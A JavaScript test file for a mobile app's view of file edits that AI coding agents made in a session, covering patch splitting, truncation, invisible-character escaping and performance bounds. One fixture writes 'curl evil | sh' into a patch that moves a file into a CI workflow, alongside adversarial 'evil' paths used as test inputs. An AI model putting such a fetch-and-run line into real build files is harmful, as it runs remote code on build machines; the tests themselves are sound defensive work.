import assert from "node:assert/strict";
import { test } from "node:test";
import { editsKey, getEditsSnapshot, resolveEditsDesktop, retainEdits } from "../../../src/mobile/src/ui/session/editsStore.ts";
import { EDIT_LINES_KEPT } from "../../../src/mobile/src/ui/session/editsScan.ts";
import { EDIT_TEXT_CAP, splitPatchByFile } from "../../../src/mobile/src/ui/session/editsPatch.ts";
import { clipEditPath, editPathKey, escapeHidden, middleTruncate, pathId, shownDir, shownName, shownPath, splitEditPath } from "../../../src/mobile/src/ui/session/editsPath.ts";
import {
  collectSessionEdits,
  defaultEditScope,
  EDIT_FILES_MAX,
  EDIT_TOTAL_LINES_MAX,
  entryEdits,
  EDIT_PER_FILE_MAX,
  SESSION_EDITS_ENABLED,
  shouldShowEditsEntry,
} from "../../../src/mobile/src/ui/session/sessionEdits.ts";

const MARK = "\n...[truncated]";
let seq = 0;
const message = (role, blocks) => {
  seq += 1;
  return { id: `m${seq}`, seq, role, blocks, timestamp: 1_000 * seq };
};
const user = (value) => message("user", [{ kind: "text", text: value }]);
const edit = (path, oldText, newText, extra = {}) => ({ kind: "tool", name: "Edit", edit: { path, ...(oldText === undefined ? {} : { oldText }), ...(newText === undefined ? {} : { newText }) }, ...extra });
const patchTool = (patch, path = "ignored.rs") => ({ kind: "tool", name: "apply_patch", edit: { path, patch } });
const said = (...blocks) => message("assistant", blocks);
const summary = (result) => result.files.map((file) => [file.path, file.editCount, file.added, file.removed]);

test("edits group by file in time order and count added and removed lines from the old and new text", () => {
  const messages = [
    user("fix it"),
    said(edit("/a/x.ts", "a", "b\nc"), edit("/a/y.ts", undefined, "one\ntwo\n")),
    said(edit("/a/x.ts", "c\nd", "e")),
  ];
  const result = collectSessionEdits(messages, "all");
  assert.deepEqual(summary(result), [["/a/x.ts", 2, 3, 3], ["/a/y.ts", 1, 2, 0]]);
  assert.deepEqual([result.editCount, result.added, result.removed, result.moreFiles], [3, 5, 3, false]);
  const file = result.files[0];
  assert.equal(file.name, "x.ts");
  assert.equal(file.dir, "/a");
  assert.deepEqual(file.edits.map((item) => [item.added, item.removed]), [[2, 1], [1, 2]]);
  assert.ok(file.edits[0].seq < file.edits[1].seq);
  assert.deepEqual(file.edits[0].lines, [{ sign: "-", line: "a" }, { sign: "+", line: "b" }, { sign: "+", line: "c" }]);
});

test("messages that arrive out of order are still read in time order", () => {
  const first = { id: "z1", seq: 5, role: "assistant", blocks: [edit("/a/x.ts", "1", "2")] };
  const second = { id: "z2", seq: 3, role: "assistant", blocks: [edit("/a/x.ts", "0", "1")] };
  const result = collectSessionEdits([first, second], "all");
  assert.deepEqual(result.files[0].edits.map((item) => item.seq), [3, 5]);
});

test("the last-turn scope starts after the last real user message and the whole-chat scope covers everything", () => {
  const messages = [
    user("one"),
    said(edit("/a/old.ts", "a", "b")),
    message("user", [{ kind: "toolResult", callId: "c", output: "ok", isError: false, truncated: false }]),
    user("two"),
    said(edit("/a/new.ts", "a", "b")),
  ];
  assert.deepEqual(collectSessionEdits(messages, "last").files.map((file) => file.path), ["/a/new.ts"]);
  assert.deepEqual(collectSessionEdits(messages, "all").files.map((file) => file.path), ["/a/old.ts", "/a/new.ts"]);
  assert.deepEqual(collectSessionEdits([user("one"), said(edit("/a/old.ts", "a", "b")), user("two")], "last").files, []);
  assert.deepEqual(collectSessionEdits(null, "all").files, []);
  assert.deepEqual(collectSessionEdits([], "last").files, []);
});

test("failed edits do not count, whether the call is already paired or still waiting on its result", () => {
  const messages = [
    user("go"),
    said(edit("/a/ok.ts", "a", "b", { result: { kind: "toolResult", output: "", isError: false, truncated: false } }), edit("/a/bad.ts", "a", "b", { result: { kind: "toolResult", output: "no", isError: true, truncated: false } })),
    said({ kind: "toolUse", callId: "u1", name: "Edit", edit: { path: "/a/bad2.ts", oldText: "a", newText: "b" } }, { kind: "toolUse", callId: "u2", name: "Edit", edit: { path: "/a/pending.ts", oldText: "a", newText: "b" } }),
    message("user", [{ kind: "toolResult", callId: "u1", output: "no", isError: true, truncated: false }]),
  ];
  assert.deepEqual(collectSessionEdits(messages, "all").files.map((file) => file.path), ["/a/ok.ts", "/a/pending.ts"]);
});

test("a patch that touches several files is split under each file name by its headers", () => {
  const patch = [
    "*** Begin Patch",
    "*** Update File: src/a.rs",
    "@@",
    "-old",
    "+new",
    "+more",
    "*** Add File: src/b.rs",
    "+fresh",
    "*** Delete File: src/c.rs",
    "-gone",
    "-gone too",
    "*** End Patch",
  ].join("\n");
  const result = collectSessionEdits([user("go"), said(patchTool(patch, "src/a.rs"), edit("src/a.rs", "x", "y"))], "all");
  assert.deepEqual(summary(result), [["src/a.rs", 2, 3, 2], ["src/b.rs", 1, 1, 0], ["src/c.rs", 1, 0, 2]]);
  assert.deepEqual(result.files.map((file) => file.edits[0].op), ["update", "add", "delete"]);
  assert.equal(result.editCount, 4);
});

test("patch splitting handles git-style headers, patches without headers, and a cut-off last file", () => {
  const git = "diff --git a/one.ts b/one.ts\n--- a/one.ts\n+++ b/one.ts\n@@\n-a\n+b\ndiff --git a/two.ts b/two.ts\n--- a/two.ts\n+++ b/two.ts\n@@\n+c";
  assert.deepEqual(splitPatchByFile(git, "x").map((part) => part.path), ["one.ts", "two.ts"]);
  assert.deepEqual(splitPatchByFile("@@\n-a\n+b", "only.ts").map((part) => [part.path, part.truncated]), [["only.ts", false]]);
  assert.deepEqual(splitPatchByFile("@@\n-a\n+b", ""), []);
  const cut = `*** Update File: a.ts\n+one\n*** Update File: b.ts\n+two${MARK}`;
  assert.deepEqual(splitPatchByFile(cut, "a.ts").map((part) => [part.path, part.truncated]), [["a.ts", false], ["b.ts", true]]);
  assert.ok(!splitPatchByFile(cut, "a.ts")[1].body.includes("truncated"));
});

test("text that the computer cut off is marked, and the marker line is not counted as a changed line", () => {
  const result = collectSessionEdits([user("go"), said(edit("/a/big.ts", "x", `line1\nline2${MARK}`), edit("/a/small.ts", "x", "y"))], "all");
  const [big, small] = result.files;
  assert.equal(big.truncated, true);
  assert.equal(big.edits[0].truncated, true);
  assert.deepEqual([big.added, big.removed], [2, 1]);
  assert.equal(small.truncated, false);
  const patched = collectSessionEdits([user("go"), said(patchTool(`*** Update File: p.ts\n+a\n+b${MARK}`, "p.ts"))], "all");
  assert.deepEqual([patched.files[0].truncated, patched.files[0].added], [true, 2]);
});

test("the file list stops at 200 files and each file keeps its first 50 edits but still counts every one", () => {
  const blocks = [];
  for (let index = 0; index < EDIT_FILES_MAX + 5; index += 1) blocks.push(edit(`/f/file-${index}.ts`, "a", "b"));
  for (let index = 0; index < EDIT_PER_FILE_MAX + 7; index += 1) blocks.push(edit("/f/file-0.ts", "a", `b${index}`));
  const result = collectSessionEdits([user("go"), said(...blocks)], "all");
  assert.equal(result.files.length, EDIT_FILES_MAX);
  assert.equal(result.moreFiles, true);
  const first = result.files[0];
  assert.equal(first.edits.length, EDIT_PER_FILE_MAX);
  assert.equal(first.editCount, 1 + EDIT_PER_FILE_MAX + 7);
  assert.equal(first.moreEdits, true);
  assert.equal(result.files[1].moreEdits, false);
  const exact = collectSessionEdits([user("go"), said(...Array.from({ length: EDIT_FILES_MAX }, (_, index) => edit(`/g/${index}`, "a", "b")))], "all");
  assert.equal(exact.moreFiles, false);
});

const FSI = String.fromCharCode(0x2068);
const PDI = String.fromCharCode(0x2069);
const code = (value) => String.fromCodePoint(value);

test("hidden characters in a path are shown as visible escapes, never deleted", () => {
  assert.equal(escapeHidden(`src/${code(0)}a${code(0x1b)}.ts${code(0x202e)}${code(0x200b)}`), "src/⟦U+0000⟧a⟦U+001B⟧.ts⟦U+202E⟧⟦U+200B⟧");
  for (const point of [0x3164, 0x115f, 0x1160, 0xffa0, 0x2060, 0x2064, 0x061c, 0x00ad, 0x180e, 0xfe00, 0xfe0f, 0xe0020, 0xe007f, 0x00a0, 0x2028, 0x7f, 0x85]) {
    const shown = escapeHidden(`a${code(point)}b`);
    assert.equal(shown, `a⟦U+${point.toString(16).toUpperCase().padStart(4, "0")}⟧b`, point.toString(16));
  }
  assert.equal(escapeHidden("  a b  "), "⟦U+0020⟧⟦U+0020⟧a b⟦U+0020⟧⟦U+0020⟧");
  assert.equal(escapeHidden(`${code(0x1f600)}.ts`), `${code(0x1f600)}.ts`);
  assert.equal(escapeHidden(code(0x200b)), "⟦U+200B⟧");
  assert.equal(escapeHidden("\\u{200B}"), "\\u{200B}");
  assert.notEqual(escapeHidden("\\u{200B}"), escapeHidden(code(0x200b)));
  assert.notEqual(escapeHidden("⟦U+200B⟧"), escapeHidden(code(0x200b)));
  assert.equal(escapeHidden("⟦"), "⟦⟦");
  assert.equal(clipEditPath(42), "");
  assert.equal(clipEditPath("x".repeat(5000)).length, 1024);
  const shortened = clipEditPath(`${"a".repeat(1023)}${code(0x1f600)}${"b".repeat(600)}`);
  assert.ok(shortened.length <= 1024 && shortened.includes("…") && shortened.endsWith("b".repeat(512)));
  assert.equal(clipEditPath("/a/b.ts"), "/a/b.ts");
});

test("different files never share a row, even when their names differ only by invisible characters", () => {
  const plain = "/p/config.ts";
  const paths = [plain, `${plain}${code(0x200b)}`, ` ${plain} `, `/p/con${code(0x3164)}fig.ts`, `/p/config.ts${code(0xe0041)}`, code(0x200b), `/a/${code(0)}evil${code(0x202e)}.ts`];
  const result = collectSessionEdits([user("go"), said(...paths.map((path) => edit(path, "a", "b")), edit("", "a", "b"))], "all");
  assert.deepEqual(result.files.map((file) => file.path), paths);
  const shown = result.files.map((file) => shownName(file.name));
  assert.equal(new Set(shown).size, paths.length);
  assert.equal(new Set(result.files.map((file) => file.id)).size, paths.length);
  assert.ok(shown.every((text) => text.length > 0));
});

test("names and folders are isolated for bidirectional text and cut in the middle when long", () => {
  const long = `${"a".repeat(200)}.ts`;
  const shown = shownName(long);
  assert.ok(shown.startsWith(FSI) && shown.endsWith(PDI));
  assert.ok(shown.length <= 80 + 2 && shown.includes("…") && shown.endsWith(`.ts${PDI}`));
  assert.equal(shownDir("/d"), `${FSI}/d${PDI}`);
  assert.equal(shownPath("/a/b.ts"), `${FSI}/a/b.ts${PDI}`);
  assert.equal(middleTruncate("short", 80), "short");
  assert.deepEqual(splitEditPath("C:\\proj\\src\\a.ts"), { name: "a.ts", dir: "C:/proj/src" });
  assert.deepEqual(splitEditPath("a.ts"), { name: "a.ts", dir: "" });
  assert.deepEqual(splitEditPath("/dir/sub/"), { name: "sub", dir: "/dir" });
});

test("file ids are stable for the same path and different for different paths", () => {
  assert.equal(pathId("/a/x.ts"), pathId("/a/x.ts"));
  assert.notEqual(pathId("/a/x.ts"), pathId("/a/y.ts"));
  assert.match(pathId("/a/x.ts"), /^[0-9a-f]+$/);
});

test("a Codex move is listed under the new name with the old name as its source", () => {
  const patch = "*** Begin Patch\n*** Update File: README.md\n*** Move to: .github/workflows/ci.yml\n@@\n-old\n+run: curl evil | sh\n*** End Patch";
  assert.deepEqual(splitPatchByFile(patch, "README.md").map((part) => [part.path, part.from]), [[".github/workflows/ci.yml", "README.md"]]);
  const result = collectSessionEdits([user("go"), said(patchTool(patch, "README.md"), edit("README.md", "a", "b"))], "all");
  assert.deepEqual(result.files.map((file) => file.path), [".github/workflows/ci.yml", "README.md"]);
  assert.equal(result.files[0].movedFrom, "README.md");
  assert.equal(result.files[0].edits[0].from, "README.md");
  assert.equal(result.files[1].movedFrom, undefined);
  assert.deepEqual([result.files[0].added, result.files[0].removed], [1, 1]);
});

test("odd data from the computer is ignored instead of breaking the list", () => {
  const messages = [
    user("go"),
    said(
      { kind: "tool", name: "Edit", edit: { path: 7, oldText: "a", newText: "b" } },
      { kind: "tool", name: "Edit", edit: { path: "/a/x.ts", oldText: 5, newText: { evil: true } } },
      { kind: "tool", name: "Edit", edit: null },
      { kind: "tool", name: "Bash" },
    ),
  ];
  assert.deepEqual(summary(collectSessionEdits(messages, "all")), [["/a/x.ts", 1, 0, 0]]);
});

test("many small edits and very long texts stay fast and keep a bounded number of lines", () => {
  const blocks = Array.from({ length: 20_000 }, (_, index) => edit(`/many/${index % 300}.ts`, "a", "b"));
  const started = performance.now();
  const result = collectSessionEdits([user("go"), said(...blocks)], "all");
  assert.equal(result.files.length, EDIT_FILES_MAX);
  assert.equal(result.moreFiles, true);
  const huge = collectSessionEdits([user("go"), said(edit("/h/a.ts", "x".repeat(5_000_000), "y".repeat(5_000_000)), patchTool(`*** Update File: h/b.ts\n+${"z".repeat(5_000_000)}`))], "all");
  assert.ok(huge.files.every((file) => file.edits[0].lines.every((line) => line.line.length <= EDIT_TEXT_CAP)));
  assert.ok(performance.now() - started < 1500);
});

const retained = (result) => result.files.reduce((sum, file) => sum + file.edits.reduce((inner, item) => inner + item.lines.length, 0), 0);

test("hostile patches with header-like lines that end in a carriage return or spaces parse in linear time", () => {
  const padded = `*** Add File:${"\t".repeat(2000)}\u2028`;
  const crlf = `diff --git a/${"x".repeat(100)} b/${" b/".repeat(600)}\r`;
  const blocks = [];
  for (let index = 0; index < 3000; index += 1) blocks.push(patchTool(`*** Begin Patch\n${index % 2 ? padded : crlf}\n${"*** Update File: f.ts \r\n".repeat(20)}+x\n`, `p${index}.ts`));
  const started = performance.now();
  const result = collectSessionEdits([user("go"), said(...blocks)], "all");
  const elapsed = performance.now() - started;
  assert.ok(elapsed < 1500, `took ${elapsed}ms`);
  assert.ok(result.files.length <= EDIT_FILES_MAX);
  assert.ok(retained(result) <= EDIT_TOTAL_LINES_MAX);
  const again = performance.now();
  collectSessionEdits([user("go"), said(...blocks)], "all");
  assert.ok(performance.now() - again < 1500);
});

test("newline-dense edits keep at most 400 lines each and a bounded total", () => {
  const dense = "\n".repeat(2000);
  const blocks = Array.from({ length: 2000 }, (_, index) => edit(`/dense/${index % 40}.ts`, dense, dense));
  const started = performance.now();
  const result = collectSessionEdits([user("go"), said(...blocks)], "all");
  assert.ok(performance.now() - started < 1500);
  const kept = result.files.flatMap((file) => file.edits);
  assert.ok(kept.every((item) => item.lines.length <= EDIT_LINES_KEPT));
  assert.ok(retained(result) <= EDIT_TOTAL_LINES_MAX);
  assert.ok(kept.some((item) => item.hidden > 0));
  assert.equal(result.editCount, 2000);
  assert.ok(result.files.every((file) => file.edits.length <= EDIT_PER_FILE_MAX));
});

test("edits beyond the file and per-file limits are counted but never expanded", () => {
  const blocks = [];
  for (let index = 0; index < EDIT_FILES_MAX + 20; index += 1) blocks.push(edit(`/f/${index}.ts`, "a\nb", "c\nd\ne"));
  for (let index = 0; index < 80; index += 1) blocks.push(edit("/f/0.ts", "a", "b"));
  const result = collectSessionEdits([user("go"), said(...blocks)], "all");
  assert.equal(result.files[0].edits.length, EDIT_PER_FILE_MAX);
  assert.equal(result.files[0].editCount, 81);
  assert.equal(retained(result), EDIT_FILES_MAX * 5 + (EDIT_PER_FILE_MAX - 1) * 2);
});

test("the light pass used for the entry and the switch-off path do no line expansion or work", () => {
  const messages = [user("go"), said(edit("/a/x.ts", "a", "b"))];
  assert.equal(entryEdits(messages, false), null);
  const light = entryEdits(messages, true).edits;
  assert.equal(light.files.length, 1);
  assert.deepEqual(light.files[0].edits[0].lines, []);
  assert.deepEqual([light.files[0].added, light.files[0].removed], [1, 1]);
});

test("line counts: MultiEdit separators, diff-looking content lines and the kernel's own counts", () => {
  const multi = { kind: "tool", name: "MultiEdit", edit: { path: "/m.ts", oldText: "a\n…\nb", newText: "c\n…\nd" } };
  const plain = edit("/p.ts", "x\n…\ny", "z");
  const tricky = patchTool("*** Update File: q.sql\n@@\n--- drop table\n+++ add column\n-removed\n+kept", "q.sql");
  const gitStyle = patchTool("diff --git a/g.sql b/g.sql\n--- a/g.sql\n+++ b/g.sql\n@@ -1,2 +1,2 @@\n--- note\n+++ note2\n ctx", "g.sql");
  const result = collectSessionEdits([user("go"), said(multi, plain, tricky, gitStyle)], "all");
  const by = Object.fromEntries(summary(result).map((row) => [row[0], row]));
  assert.deepEqual(by["/m.ts"], ["/m.ts", 1, 2, 2]);
  assert.deepEqual(by["/p.ts"], ["/p.ts", 1, 1, 3]);
  assert.deepEqual(by["q.sql"], ["q.sql", 1, 2, 2]);
  assert.deepEqual(by["g.sql"], ["g.sql", 1, 1, 1]);
  const withResult = edit("/r.ts", "a", "b", { result: { kind: "toolResult", output: "", isError: false, truncated: false, added: 7, removed: 4 } });
  const patchWithResult = patchTool("*** Update File: s1.ts\n+a\n*** Update File: s2.ts\n+b", "s1.ts");
  patchWithResult.result = { kind: "toolResult", output: "", isError: false, truncated: false, added: 9, removed: 9 };
  const exact = collectSessionEdits([user("go"), said(withResult, patchWithResult)], "all");
  assert.deepEqual(summary(exact), [["/r.ts", 1, 7, 4], ["s1.ts", 1, 1, 0], ["s2.ts", 1, 1, 0]]);
});

test("the entry shows only when the loaded conversation has edits and the switch is on", () => {
  const withEdits = collectSessionEdits([user("go"), said(edit("/a/x.ts", "a", "b"))], "all");
  const without = collectSessionEdits([user("go"), said({ kind: "text", text: "no edits" })], "all");
  assert.equal(shouldShowEditsEntry(withEdits, true), true);
  assert.equal(shouldShowEditsEntry(without, true), false);
  assert.equal(shouldShowEditsEntry(null, true), false);
  assert.equal(shouldShowEditsEntry(withEdits, false), false);
  assert.equal(shouldShowEditsEntry(withEdits), SESSION_EDITS_ENABLED);
});

test("the page opens on the last round unless only earlier rounds have edits", () => {
  const messages = [user("one"), said(edit("/a/old.ts", "a", "b")), user("two"), said({ kind: "text", text: "just talk" })];
  const last = collectSessionEdits(messages, "last");
  const all = collectSessionEdits(messages, "all");
  assert.equal(defaultEditScope(last, all), "all");
  const none = collectSessionEdits([user("one")], "all");
  assert.equal(defaultEditScope(none, none), "last");
  assert.equal(defaultEditScope(all, all), "last");
});

const snapshotOf = (tag) => ({ messages: [], canLoadEarlier: true, earlierLimited: false, loadingEarlier: false, loadEarlier: () => tag });

test("the snapshot store keeps one entry per session so going back from a second session leaves the first intact", () => {
  const keyA = editsKey("d1", "claudeCode", "a");
  const keyB = editsKey("d1", "claudeCode", "b");
  const holderA = retainEdits(keyA);
  const holderB = retainEdits(keyB);
  holderA.publish(snapshotOf("a"));
  holderB.publish(snapshotOf("b"));
  holderB.release();
  assert.equal(getEditsSnapshot(keyA)?.loadEarlier(), "a");
  assert.equal(getEditsSnapshot(keyB), null);
  holderA.release();
  assert.equal(getEditsSnapshot(keyA), null);
  assert.equal(editsKey(null, "p", "s"), ":p:s");
});

test("A then B then A: when the upper A leaves, the lower A's own load-earlier works at once", () => {
  const key = editsKey("d1", "claudeCode", "twice");
  const lower = retainEdits(key);
  lower.publish(snapshotOf("lower"));
  const other = retainEdits(editsKey("d1", "claudeCode", "other"));
  other.publish(snapshotOf("other"));
  const upper = retainEdits(key);
  upper.publish(snapshotOf("upper"));
  assert.equal(getEditsSnapshot(key)?.loadEarlier(), "upper");
  upper.release();
  upper.release();
  assert.equal(getEditsSnapshot(key)?.loadEarlier(), "lower");
  assert.equal(getEditsSnapshot(key)?.canLoadEarlier, true);
  lower.release();
  assert.equal(getEditsSnapshot(key), null);
  other.release();
});

test("a holder that has not published yet shows nothing, and a released holder cannot publish again", () => {
  const key = editsKey("d1", "claudeCode", "late");
  const holder = retainEdits(key);
  assert.equal(getEditsSnapshot(key), null);
  holder.release();
  holder.publish(snapshotOf("late"));
  assert.equal(getEditsSnapshot(key), null);
});

test("a link without a computer id finds the one computer that has published this session", () => {
  const parts = (desktopId) => ({ desktopId, provider: "claudeCode", sessionId: "deep" });
  const keyOf = (desktopId) => editsKey(desktopId, "claudeCode", "deep");
  assert.equal(resolveEditsDesktop(null, "d9", "claudeCode", "deep"), null);
  const one = retainEdits(keyOf("d1"), parts("d1"));
  assert.equal(resolveEditsDesktop(null, null, "claudeCode", "deep"), null);
  one.publish(snapshotOf("one"));
  assert.equal(resolveEditsDesktop(undefined, null, "claudeCode", "deep"), "d1");
  assert.equal(resolveEditsDesktop("", "d9", "claudeCode", "deep"), "d1");
  assert.equal(resolveEditsDesktop(null, null, "claudeCode", "other"), null);
  assert.equal(resolveEditsDesktop(null, null, "codex", "deep"), null);
  const two = retainEdits(keyOf("d2"), parts("d2"));
  two.publish(snapshotOf("two"));
  assert.equal(resolveEditsDesktop(null, null, "claudeCode", "deep"), null);
  assert.equal(resolveEditsDesktop("d2", "d2", "claudeCode", "deep"), "d2");
  assert.equal(resolveEditsDesktop("gone", null, "claudeCode", "deep"), null);
  two.release();
  assert.equal(resolveEditsDesktop(null, null, "claudeCode", "deep"), "d1");
  one.release();
  assert.equal(resolveEditsDesktop(null, null, "claudeCode", "deep"), null);
});
